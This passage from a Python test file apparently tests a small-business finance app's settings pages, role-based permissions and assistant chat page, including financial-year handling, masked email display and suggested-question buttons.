        assert (period.start, period.end) == (date(2026, 1, 1), today)
    with financial_year(7):
        assert financial_year_start(date(2026, 3, 1)) == date(2025, 7, 1)
    assert financial_year_start(today) == date(2026, 4, 1)  # back to April afterwards


# ---------------------------------------------------------------------------------------------------- Settings (Phase 4.6)


def test_settings_saves_the_account_name_and_shows_the_email_read_only():
    owner = sign_up()
    at = open_page(run(token=owner.token), "settings")  # Settings → Account (Phase 8.3)
    assert "ra•••@example.com" in text(at) and not [t for t in at.text_input if t.label == "Email"]  # shown masked, not editable
    next(t for t in at.text_input if t.label == "Your name").set_value("Ravi K. Sharma")
    next(b for b in at.button if b.label == "Save").click()
    run(at)
    assert services().accounts.principal_for(owner.token).user.display_name == "Ravi K. Sharma"
    next(t for t in at.text_input if t.label == "Your name").set_value("   ")
    next(b for b in at.button if b.label == "Save").click()
    run(at)
    assert "Enter your name" in text(at)


def test_settings_business_form_by_role():
    owner = sign_up()
    admin = invite(owner.token, Role.ADMIN, "asha@example.com", "Asha")
    viewer = invite(owner.token, Role.VIEWER, "vik@example.com", "Vik")
    def save_city(at, city):  # the City row's own Edit form (Settings → Business profile, Phase 8.3)
        next(t for t in at.text_input if t.label == "City (optional)").set_value(city)
        next(b for b in at.button if b.label == "Save" and b.proto.form_id == "fq_set_biz_city").click()
        run(at)

    at = open_page(run(token=owner.token), "settings-business")
    save_city(at, "Nashik")
    next(s for s in at.selectbox if s.label == "Financial year starts in").set_value(1)
    run(at)
    business = ctx_for(owner.token).business
    assert (business.city, business.fy_start_month) == ("Nashik", 1)
    assert any(link in str(at) for link in ("members",))  # the Owner manages the team

    at = open_page(run(token=admin.token), "settings-business")
    assert not [s for s in at.selectbox if s.label == "Financial year starts in"]  # Owner only: shown as a value
    save_city(at, "Pune")
    assert ctx_for(owner.token).business.city == "Pune" and ctx_for(owner.token).business.fy_start_month == 1
    at = open_page(at, "settings-ai")
    assert next(t for t in at.toggle if t.label == "Use AI to write explanations").disabled  # Owner only

    at = open_page(run(token=viewer.token), "settings-business")
    assert not [t for t in at.text_input if t.label == "Business name"]
    assert "Only an Owner or Admin can change these." in text(at)


def test_settings_shows_nothing_technical():
    at = open_page(run(token=sign_up().token), "settings")
    page = text(at).lower()
    for word in ("environment", "database", "sqlite", "api key", "timeout", "log level", "test connection", "base url", "model"):
        assert word not in page, word


# ---------------------------------------------------------------------------------------------------- Assistant page (Phase 4.6)


def test_the_assistant_page_suggests_answers_and_starts_over():
    owner = sign_up()
    import_examples(ctx_for(owner.token))
    at = open_page(run(token=owner.token), "assistant")
    page = text(at)
    assert "Ravi" in page and "Good " in page and not bubbles(at)  # the new chat screen (Shell.dc.html)
    assert [b.label for b in at.button if str(b.key or "").startswith("fq_assistant_chip_")] == [
        "Who owes me money?", "What is running low?", "Will cash run short?", "Sales this month"]
    assert "New chat" not in [b.label for b in at.button]  # nothing to clear yet
    at.chat_input[0].set_value("How much cash do I have?").run()
    assert not at.exception and bubbles(at) == 1
    assert "Verified answer" in text(at) and "Show the numbers" in [b.label for b in at.button]  # said in the (i); the quiet row (8.3)
    next(b for b in at.button if b.label == "New chat").click()
    run(at)
    assert not bubbles(at) and "Good " in text(at)


def test_a_question_asked_on_home_is_answered_on_the_assistant_page():
    owner = sign_up()
    import_examples(ctx_for(owner.token))
    at = run(token=owner.token)
    at.text_input(key="fq_home_question").input("Who owes me money?")
    next(b for b in at.button if b.label == "Ask").click().run()  # the Assistant card on Home
    at = run(at) if not bubbles(at) else at  # the switch to the Assistant page takes one more run here
    assert not at.exception
    assert bubbles(at) == 1 and "Who owes me money?" in text(at)
